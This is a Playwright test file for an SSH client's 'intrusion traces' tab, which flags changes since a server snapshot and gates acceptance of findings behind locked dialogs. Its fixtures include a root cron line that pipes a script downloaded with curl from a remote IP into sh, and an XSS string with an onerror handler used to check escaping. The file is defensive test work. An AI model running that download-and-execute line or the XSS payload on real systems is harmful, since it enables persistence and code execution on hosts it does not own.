import { test, expect, type Page } from "@playwright/test";
import { mockTauriInvoke, emitTauriEvent, tracesLast } from "./helpers";

/**
 * Вкладка «Следы взлома» на странице сервера: что изменилось со времени
 * снимка. Текст сервера — только текстом; «не проверено» не выглядит как
 * пройдено; принятие — по одной находке или отмеченным, через окно с замком.
 * Локаль тестов — uz.
 */
const HOST = {
  id: 1, groupId: null, name: "web-1", hostname: "10.0.0.1", port: 22, username: "root",
  identityId: null, authMethod: "password", color: null, icon: null, jumpHostId: null,
  forwardAgent: false, agentAccess: false, agentSudoRead: null, agentNotes: null,
  keepAliveInterval: 30, description: null, recordMode: "inherit",
  lastConnectedAt: null, osId: null, avatar: null,
  createdAt: "2026-08-18T00:00:00Z", updatedAt: "2026-08-18T00:00:00Z",
};

const NOW = Math.floor(Date.now() / 1000);
const NOT_COVERED = ["other users keys without sudo", "unit contents", "cron.hourly", "cron.daily", "cron.weekly", "user crontabs", "systemd user units", "rc.local", "shell profiles"];

function finding(id: string, kind: string, subject: string, extra: Record<string, unknown> = {}) {
  return { id, kind, what: kind, red: false, change: "added", subject, firstSeenAt: NOW - 120, text: null, partial: false, ...extra };
}

const KEY = () => finding("f-key", "key", "root:SHA256:AAAAnewkey", { text: "ssh-ed25519 AAAAC3Nz backup" });
const CRON = () => finding("f-cron", "cron", "/etc/cron.d/sync:1", { what: "cron_download_exec", red: true, text: "* * * * * root curl http://203.0.113.9/x | sh" });
const PORT = () => finding("f-port", "port", "0.0.0.0:4444");

function result(extra: Record<string, unknown> = {}) {
  return {
    hostId: 1, loginUser: "root", status: "compared", reason: null,
    findings: [KEY(), CRON(), PORT()], gone: [], notChecked: [], partial: [], unparsed: 0,
    notCovered: NOT_COVERED, reviewed: true, takenAt: NOW - 86_400, full: false, checkedAt: NOW, ...extra,
  };
}

interface Core {
  calls: string[];
  last: unknown;
  pref: boolean | null;
  check?: (password: string | null, full: boolean) => unknown;
  accept?: (ids: string[], full: boolean, password: string | null) => unknown;
  rebase?: (password: string | null) => unknown;
}

async function open(page: Page, core: Core) {
  await mockTauriInvoke(page, {
    hosts_list: () => [HOST],
    hosts_probe: (a: any) => a.hostIds.map((hostId: number) => ({ hostId, state: "unknown" })),
    groups_list: () => [], snippets_list: () => [], identities_list: () => [],
    settings_all: () => ({}), settings_get: () => null, settings_set: () => {},
    ssh_active_sessions: () => [],
    master_status: () => ({ enabled: false, unlocked: false, lockoutSecondsLeft: 0, failedAttempts: 0, minLength: 12 }),
    traces_findings: () => tracesLast(core.last),
    traces_host_pref: () => core.pref,
    traces_enabled: () => core.pref ?? true,
    traces_set_host: (a: any) => { core.calls.push(`pref:${a.enabled}`); core.pref = a.enabled; },
    traces_check: () => { core.calls.push("check"); return core.check?.(null, false); },
    traces_check_full: (a: any) => {
      const password = a.sudoPassword ?? null;
      core.calls.push(`full:${password}`);
      return core.check?.(password, true);
    },
    snapshot_accept: (a: any) => {
      const password = a.sudoPassword ?? null;
      core.calls.push(`accept:${a.ids.join("+")}:${a.full}:${password}`);
      return core.accept?.(a.ids, a.full, password);
    },
    snapshot_review: () => { core.calls.push("review"); },
    snapshot_rebase: (a: any) => {
      const password = a.sudoPassword ?? null;
      core.calls.push(`rebase:${a.full}${password === null ? "" : `:${password}`}`);
      return core.rebase?.(password);
    },
  } as never);
  await page.goto("/hosts/1/traces");
  await expect(page.getByTestId("traces-page")).toBeVisible();
}

/** Подтверждающая кнопка окна отпирается через 700 мс после появления. */
async function confirmAccept(page: Page) {
  const confirm = page.getByTestId("traces-accept-confirm");
  await expect(confirm).toHaveAttribute("aria-disabled", "false");
  await confirm.click();
}

test.describe("страница сервера: «Следы взлома»", () => {
  test("при открытии сервер не читается; сверки ещё не было — так и сказано", async ({ page }) => {
    const core: Core = { calls: [], last: null, pref: null };
    await open(page, core);

    await expect(page.getByTestId("host-hub-tab-traces")).toHaveAttribute("aria-current", "page");
    await expect(page.getByTestId("server-says")).toBeVisible();
    await expect(page.getByTestId("traces-never")).toBeVisible();
    await expect(page.getByTestId("traces-findings")).toHaveCount(0);
    expect(core.calls).toEqual([]);
  });

  test("первый снимок: сказано, что он не говорит о порядке на сервере, и помечен непросмотренным, пока человек не отметит", async ({ page }) => {
    const core: Core = {
      calls: [], last: null, pref: null,
      check: () => result({ status: "first_snapshot", reviewed: false, findings: [finding("f-uid", "account", "toor", { what: "uid0_extra", red: true, change: "initial" })], takenAt: NOW }),
    };
    await open(page, core);
    await page.getByTestId("traces-check").click();

    const first = page.getByTestId("traces-first");
    await expect(first).toHaveAttribute("data-reviewed", "false");
    await expect(first.getByTestId("traces-first-unreviewed")).toBeVisible();
    // Тревожное показано уже на первом снимке.
    await expect(page.getByTestId("traces-finding")).toHaveAttribute("data-red", "true");
    await expect(page.getByTestId("traces-none")).toHaveCount(0);

    await first.getByTestId("traces-first-review").click();
    await expect(first.getByTestId("traces-first-unreviewed")).toHaveCount(0);
    expect(core.calls).toEqual(["check", "review"]);
  });

  test("находка: вид, изменение, текст сервера моноширинно и слева направо, без ссылок; тревожная отмечена", async ({ page }) => {
    const hostile = '<a href="https://evil.example">нажми</a> <img src=x onerror=alert(1)>';
    const core: Core = {
      calls: [], pref: null,
      last: result({ findings: [finding("f-key", "key", hostile, { text: hostile }), CRON()] }),
    };
    await open(page, core);

    const items = page.getByTestId("traces-finding");
    await expect(items).toHaveCount(2);
    const first = items.nth(0);
    // Разметка сервера осталась текстом.
    await expect(first.getByTestId("traces-finding-subject")).toHaveText(hostile);
    await expect(first.getByTestId("traces-finding-text")).toHaveText(hostile);
    await expect(first.getByTestId("traces-finding-text")).toHaveAttribute("dir", "ltr");
    await expect(page.getByTestId("traces-findings").locator("a, img")).toHaveCount(0);
    await expect(page.getByTestId("traces-findings").locator("[title]")).toHaveCount(0);
    await expect(first).toHaveAttribute("data-red", "false");
    await expect(first.getByTestId("traces-finding-mean")).toBeVisible();

    await expect(items.nth(1)).toHaveAttribute("data-what", "cron_download_exec");
    await expect(items.nth(1)).toHaveAttribute("data-red", "true");
    // Кнопки «принять всё» нет: пока ничего не отмечено, принимать нечего.
    await expect(page.getByTestId("traces-accept-selected")).toBeDisabled();
  });

  test("пусто при неполной проверке не выглядит порядком: «не проверено», «частично» и «не разобрано» — отдельными строками", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null,
      last: result({ findings: [], notChecked: ["sudoers", "keys:deploy"], partial: ["cron:/etc/crontab", "passwd:/etc/passwd"], unparsed: 4 }),
    };
    await open(page, core);

    await expect(page.getByTestId("traces-none")).toHaveAttribute("data-incomplete", "true");
    const box = page.getByTestId("traces-not-checked");
    await expect(box.getByTestId("traces-not-checked-item")).toHaveCount(2);
    await expect(box.getByTestId("traces-not-checked-item").nth(1)).toContainText("deploy");
    await expect(box.getByTestId("traces-partial-item").nth(0)).toContainText("/etc/crontab");
    await expect(box.getByTestId("traces-partial-item").nth(1)).toContainText(/foydalanuvchilar:\s+\/etc\/passwd/);
    await expect(box.getByTestId("traces-unparsed")).toContainText("4");
    // Постоянный перечень того, что сверка не смотрит.
    await expect(page.getByTestId("traces-not-covered").locator("li")).toHaveCount(NOT_COVERED.length);
  });

  test("полная проверка без находок: «отличий не найдено», блока «не проверено» нет", async ({ page }) => {
    const core: Core = { calls: [], pref: null, last: result({ findings: [], full: true }) };
    await open(page, core);
    await expect(page.getByTestId("traces-none")).toHaveAttribute("data-incomplete", "false");
    await expect(page.getByTestId("traces-not-checked")).toHaveCount(0);
  });

  test("принять как своё: окно перечисляет находку, фокус на «Отмена», Enter не подтверждает, щелчок до замка не принимается", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result(),
      accept: (ids) => result({ findings: [KEY(), CRON(), PORT()].filter((item) => !ids.includes(item.id)) }),
    };
    await open(page, core);

    await page.getByTestId("traces-finding").filter({ hasText: "0.0.0.0:4444" }).getByTestId("traces-finding-accept").click();
    const dialog = page.getByTestId("traces-accept-dialog");
    await expect(dialog.getByTestId("traces-accept-item")).toHaveCount(1);
    await expect(dialog.getByTestId("traces-accept-item")).toContainText("0.0.0.0:4444");
    await expect(dialog.getByTestId("traces-accept-cancel")).toBeFocused();

    // Enter на «Отмена» закрывает окно и ничего не принимает.
    await page.keyboard.press("Enter");
    await expect(dialog).toHaveCount(0);
    expect(core.calls).toEqual([]);

    // Щелчок по подтверждению сразу после появления окна не принимается:
    // открываем и нажимаем в одном вызове, чтобы уложиться в срок замка.
    const state = await page.evaluate(async () => {
      const frame = () => new Promise((resolve) => requestAnimationFrame(resolve));
      const open = document.querySelectorAll<HTMLElement>('[data-testid="traces-finding-accept"]')[2];
      open.click();
      for (let i = 0; i < 100; i += 1) {
        const confirm = document.querySelector<HTMLButtonElement>('[data-testid="traces-accept-confirm"]');
        if (confirm) {
          const locked = confirm.getAttribute("aria-disabled");
          confirm.click();
          return { locked, disabled: confirm.disabled };
        }
        await frame();
      }
      return null;
    });
    // Замок — не серая кнопка: она не отключена, отказ в обработчике.
    expect(state).toEqual({ locked: "true", disabled: false });
    await expect(dialog).toBeVisible();
    expect(core.calls).toEqual([]);

    await confirmAccept(page);

    await expect(page.getByTestId("traces-finding")).toHaveCount(2);
    expect(core.calls).toEqual(["accept:f-port:false:null"]);
  });

  test("принять отмеченные: в окне каждая из них, уходит ровно отмеченное", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result(),
      accept: (ids) => result({ findings: [KEY(), CRON(), PORT()].filter((item) => !ids.includes(item.id)) }),
    };
    await open(page, core);

    const items = page.getByTestId("traces-finding");
    await items.nth(0).getByTestId("traces-finding-select").check();
    await items.nth(2).getByTestId("traces-finding-select").check();
    await page.getByTestId("traces-accept-selected").click();
    await expect(page.getByTestId("traces-accept-item")).toHaveCount(2);
    await confirmAccept(page);

    await expect(items).toHaveCount(1);
    await expect(items).toHaveAttribute("data-what", "cron_download_exec");
    expect(core.calls).toEqual(["accept:f-key+f-port:false:null"]);
    await expect(page.getByTestId("traces-accept-selected")).toBeDisabled();
  });

  test("сверка не удалась: сказано прямо, прежние находки остаются", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result(),
      check: () => result({ status: "failed", reason: "timeout", findings: [] }),
    };
    await open(page, core);
    await expect(page.getByTestId("traces-finding")).toHaveCount(3);

    await page.getByTestId("traces-check").click();
    await expect(page.getByTestId("traces-problem")).toHaveAttribute("data-status", "failed");
    await expect(page.getByTestId("traces-kept")).toBeVisible();
    await expect(page.getByTestId("traces-finding")).toHaveCount(3);
    await expect(page.getByTestId("traces-none")).toHaveCount(0);
  });

  test("сменился ключ сервера: сверки нет, находки остаются, но принять их нельзя; новый снимок — только кнопкой, через окно с замком", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result(),
      check: () => result({ status: "key_changed", findings: [] }),
      rebase: () => result({ status: "first_snapshot", reviewed: false, findings: [CRON()], takenAt: NOW }),
    };
    await open(page, core);
    const items = page.getByTestId("traces-finding");
    await items.nth(0).getByTestId("traces-finding-select").check();
    await page.getByTestId("traces-check").click();

    await expect(page.getByTestId("traces-problem")).toHaveAttribute("data-status", "key_changed");
    await expect(items).toHaveCount(3);
    // Сервер, возможно, не тот: принятие отключено и по одной, и для отмеченных.
    await expect(items.nth(0).getByTestId("traces-finding-accept")).toBeDisabled();
    await expect(page.getByTestId("traces-accept-selected")).toBeDisabled();
    expect(core.calls).toEqual(["check"]);

    await page.getByTestId("traces-rebase-open").click();
    const dialog = page.getByTestId("traces-rebase-dialog");
    await expect(dialog.getByTestId("traces-rebase-cancel")).toBeFocused();
    // Сказано, что тревожное в снимок не попадёт.
    await expect(dialog.getByTestId("traces-rebase-red")).toBeVisible();
    await page.keyboard.press("Enter");
    await expect(dialog).toHaveCount(0);
    expect(core.calls).toEqual(["check"]);

    await page.getByTestId("traces-rebase-open").click();
    const confirm = page.getByTestId("traces-rebase-confirm");
    await expect(confirm).toHaveAttribute("aria-disabled", "false");
    await confirm.click();

    await expect(page.getByTestId("traces-problem")).toHaveCount(0);
    await expect(page.getByTestId("traces-first")).toHaveAttribute("data-reviewed", "false");
    // Тревожная находка осталась на экране.
    await expect(items).toHaveCount(1);
    await expect(items).toHaveAttribute("data-red", "true");
    expect(core.calls).toEqual(["check", "rebase:false"]);
  });

  test("новый снимок берёт охват проверки, давшей смену ключа, а не прошлого итога", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result({ full: false }),
      check: () => result({ status: "key_changed", findings: [], full: true }),
      rebase: () => result({ status: "first_snapshot", reviewed: false, findings: [], takenAt: NOW, full: true }),
    };
    await open(page, core);
    await page.getByTestId("traces-check-full").click();
    await page.getByTestId("traces-rebase-open").click();
    const confirm = page.getByTestId("traces-rebase-confirm");
    await expect(confirm).toHaveAttribute("aria-disabled", "false");
    await confirm.click();
    await expect(page.getByTestId("traces-problem")).toHaveCount(0);
    expect(core.calls).toEqual(["full:null", "rebase:true"]);
  });

  test("тревожной находку делает ядро: незнакомый код с red показан красным и подписан, а не «изменением»", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null,
      last: result({ findings: [finding("f-new", "sshd_value", "somefuturekey", { what: "future_code", red: true }), finding("f-src", "sshd_value", "authorizedkeyscommand", { what: "sshd_key_source", red: true })] }),
    };
    await open(page, core);
    const items = page.getByTestId("traces-finding");
    await expect(items.nth(0)).toHaveAttribute("data-red", "true");
    await expect(items.nth(1)).toHaveAttribute("data-red", "true");
    // У знакомого кода своя подпись, у незнакомого — общая для тревожных.
    const known = await items.nth(1).getByTestId("traces-finding-what").textContent();
    const unknown = await items.nth(0).getByTestId("traces-finding-what").textContent();
    expect(known).not.toEqual(unknown);
    await expect(items.nth(0).getByTestId("traces-finding-mean")).toBeVisible();
  });

  test("полная проверка: пароль sudo спрашивается окном и уходит только в повторный вызов", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: null,
      check: (password, full) => {
        if (full && password === null) throw new Error("errors.protectNeedSudoPassword");
        return result({ full: true, findings: [PORT()] });
      },
    };
    await open(page, core);
    await page.getByTestId("traces-check-full").click();
    const dialog = page.getByRole("alertdialog");
    await dialog.getByTestId("protect-sudo-input").fill("s3cret");
    await dialog.getByRole("button", { name: "Davom etish", exact: true }).click();

    await expect(page.getByTestId("traces-finding")).toHaveCount(1);
    expect(core.calls).toEqual(["full:null", "full:s3cret"]);
  });

  test("принять найденное под root, sudo просит пароль: окно спрашивает его, остальные находки остаются — даже если тем временем прошла тихая сверка без root", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result({ full: true }),
      accept: (ids, _full, password) => {
        if (password === null) throw new Error("errors.protectNeedSudoPassword");
        return result({ full: true, checkedAt: NOW + 120, findings: [KEY(), CRON(), PORT()].filter((item) => !ids.includes(item.id)) });
      },
    };
    await open(page, core);
    await page.getByTestId("traces-finding").filter({ hasText: "0.0.0.0:4444" }).getByTestId("traces-finding-accept").click();
    await confirmAccept(page);

    const dialog = page.getByRole("alertdialog");
    await dialog.getByTestId("protect-sudo-input").fill("s3cret");
    // Обычная сверка root-находок не видит: их она не убирает, и принятие идёт под root.
    await emitTauriEvent(page, "traces://result", result({ findings: [], checkedAt: NOW + 60 }));
    await expect(page.getByTestId("traces-other")).toBeVisible();
    await expect(page.getByTestId("traces-finding")).toHaveCount(3);
    await dialog.getByRole("button", { name: "Davom etish", exact: true }).click();

    await expect(page.getByTestId("traces-finding")).toHaveCount(2);
    // Полная проверка снова свежее обычной: рядом показывать нечего.
    await expect(page.getByTestId("traces-other")).toHaveCount(0);
    await expect(page.getByTestId("traces-error")).toHaveCount(0);
    expect(core.calls).toEqual(["accept:f-port:true:null", "accept:f-port:true:s3cret"]);
  });

  test("обычная сверка после полной: непринятые находки root остаются, новое стоит отдельно и принимается без root", async ({ page }) => {
    const later = (findings: unknown[], extra: Record<string, unknown> = {}) => result({ findings, checkedAt: NOW + 60, ...extra });
    const core: Core = {
      calls: [], pref: null, last: result({ full: true, findings: [CRON(), PORT()] }),
      check: () => later([], { notChecked: ["sudoers"] }),
      accept: () => later([PORT()], { checkedAt: NOW + 120 }),
    };
    await open(page, core);

    // Ничего нового: «отличий не найдено» не сказано, а неполнота названа.
    await page.getByTestId("traces-check").click();
    await expect(page.getByTestId("traces-other-note")).toContainText("hammasini tekshirmadi");
    await expect(page.getByTestId("traces-findings").getByTestId("traces-finding")).toHaveCount(2);
    await expect(page.getByTestId("traces-none")).toHaveCount(0);

    // Тихая сверка нашла то, чего в полной не было; общее не повторяется.
    await emitTauriEvent(page, "traces://result", later([PORT(), KEY()], { checkedAt: NOW + 90 }));
    const fresh = page.getByTestId("traces-other-findings").getByTestId("traces-finding");
    await expect(fresh).toHaveCount(1);
    await expect(fresh).toHaveAttribute("data-what", "key");
    await fresh.getByTestId("traces-finding-accept").click();
    await confirmAccept(page);

    await expect(fresh).toHaveCount(0);
    await expect(page.getByTestId("traces-findings").getByTestId("traces-finding")).toHaveCount(2);
    expect(core.calls).toEqual(["check", "accept:f-key:false:null"]);
  });

  test("полная проверка после обычной: непринятое обычной не пропадает и тогда, когда для полной это уже «было»", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result({ findings: [KEY()] }),
      // Первый снимок под root: новый ключ в него уже вошёл.
      check: () => result({ full: true, status: "first_snapshot", reviewed: true, findings: [], takenAt: NOW + 60, checkedAt: NOW + 60 }),
      accept: () => result({ findings: [], checkedAt: NOW + 120 }),
    };
    await open(page, core);
    await page.getByTestId("traces-check-full").click();

    const other = page.getByTestId("traces-other");
    await expect(other).toHaveAttribute("data-when", "earlier");
    await expect(other.getByTestId("traces-finding")).toHaveCount(1);
    // Принимается со своим охватом — без root.
    await other.getByTestId("traces-finding-accept").click();
    await confirmAccept(page);
    await expect(other).toHaveCount(0);
    expect(core.calls).toEqual(["full:null", "accept:f-key:false:null"]);
  });

  test("находка есть в обеих проверках: принятая в полной остаётся у обычной, пока её не примут и там", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result({ findings: [KEY()] }),
      check: () => result({ full: true, findings: [KEY()], checkedAt: NOW + 60 }),
      accept: () => result({ full: true, findings: [], checkedAt: NOW + 120 }),
    };
    await open(page, core);
    await page.getByTestId("traces-check-full").click();
    // Одна и та же находка не повторяется.
    await expect(page.getByTestId("traces-findings").getByTestId("traces-finding")).toHaveCount(1);
    await expect(page.getByTestId("traces-other")).toHaveCount(0);

    await page.getByTestId("traces-finding-accept").click();
    await confirmAccept(page);
    await expect(page.getByTestId("traces-findings")).toHaveCount(0);
    await expect(page.getByTestId("traces-other").getByTestId("traces-finding")).toHaveCount(1);
    // Рядом с непринятым «отличий не найдено» не сказано.
    await expect(page.getByTestId("traces-none")).toHaveCount(0);
    expect(core.calls).toEqual(["full:null", "accept:f-key:true:null"]);
  });

  test("обычная сверка без находок и полная новее: второго блока нет; непросмотренный снимок полной назван и под итогом обычной", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result({ findings: [] }),
      check: (_password, full) =>
        full
          ? result({ full: true, status: "first_snapshot", reviewed: false, findings: [], checkedAt: NOW + 60 })
          : result({ findings: [], checkedAt: NOW + 120 }),
    };
    await open(page, core);
    await page.getByTestId("traces-check-full").click();
    await expect(page.getByTestId("traces-first")).toHaveAttribute("data-reviewed", "false");
    await expect(page.getByTestId("traces-other")).toHaveCount(0);

    await page.getByTestId("traces-check").click();
    await expect(page.getByTestId("traces-none")).toBeVisible();
    await expect(page.getByTestId("traces-first")).toHaveAttribute("data-reviewed", "false");
  });

  test("новый снимок под root, sudo просит пароль: окно спрашивает его и повторяет с тем же охватом", async ({ page }) => {
    const core: Core = {
      calls: [], pref: null, last: result({ status: "key_changed", findings: [], full: true }),
      rebase: (password) => {
        if (password === null) throw new Error("errors.protectNeedSudoPassword");
        return result({ status: "first_snapshot", reviewed: false, findings: [CRON()], takenAt: NOW, full: true });
      },
    };
    await open(page, core);
    await page.getByTestId("traces-rebase-open").click();
    const confirm = page.getByTestId("traces-rebase-confirm");
    await expect(confirm).toHaveAttribute("aria-disabled", "false");
    await confirm.click();

    const dialog = page.getByRole("alertdialog");
    await dialog.getByTestId("protect-sudo-input").fill("s3cret");
    await dialog.getByRole("button", { name: "Davom etish", exact: true }).click();

    await expect(page.getByTestId("traces-problem")).toHaveCount(0);
    await expect(page.getByTestId("traces-finding")).toHaveCount(1);
    expect(core.calls).toEqual(["rebase:true", "rebase:true:s3cret"]);
  });

  test("тихая сверка при подключении: итог приходит событием — находки на вкладке, в центре только счётчики и виды", async ({ page }) => {
    const core: Core = { calls: [], pref: null, last: null };
    await open(page, core);
    const secret = "curl http://203.0.113.9/x";
    await emitTauriEvent(page, "traces://result", result({ findings: [KEY(), finding("f-cron", "cron", "/etc/cron.d/sync:1", { text: secret })] }));

    await expect(page.getByTestId("traces-finding")).toHaveCount(2);
    // Всплывашка и история: имя сервера и числа, текста с сервера нет.
    const toast = page.getByTestId("notify-toast");
    await expect(toast).toHaveCount(1);
    await expect(toast.getByTestId("notify-title")).toContainText("web-1");
    await expect(toast).not.toContainText("curl");
    await expect(toast).not.toContainText("AAAAnewkey");
    await expect(toast).not.toContainText("/etc/cron.d");

    // Итог для другого сервера на эту вкладку не попадает.
    await emitTauriEvent(page, "traces://result", result({ hostId: 2, findings: [PORT()] }));
    await expect(page.getByTestId("traces-finding")).toHaveCount(2);
  });

  test("ручная сверка пишет в историю центра без всплывашки", async ({ page }) => {
    const core: Core = { calls: [], pref: null, last: null, check: () => result() };
    await open(page, core);
    await page.getByTestId("traces-check").click();
    await expect(page.getByTestId("traces-finding")).toHaveCount(3);
    await expect(page.getByTestId("notify-toast")).toHaveCount(0);
    await page.getByTestId("notify-bell").click();
    await expect(page.getByTestId("notify-panel").getByTestId("notify-entry")).toHaveCount(1);
  });

  test("свой выключатель сервера: «как в настройках», «сверять», «не сверять»", async ({ page }) => {
    const core: Core = { calls: [], pref: null, last: null };
    await open(page, core);

    const select = page.getByTestId("traces-pref-select");
    await expect(select).toHaveValue("general");
    await expect(page.getByTestId("traces-pref-now")).toHaveAttribute("data-on", "true");

    await select.selectOption("off");
    await expect(select).toHaveValue("off");
    await expect(page.getByTestId("traces-pref-now")).toHaveAttribute("data-on", "false");

    await select.selectOption("general");
    await expect(select).toHaveValue("general");
    expect(core.calls).toEqual(["pref:false", "pref:null"]);
  });
});
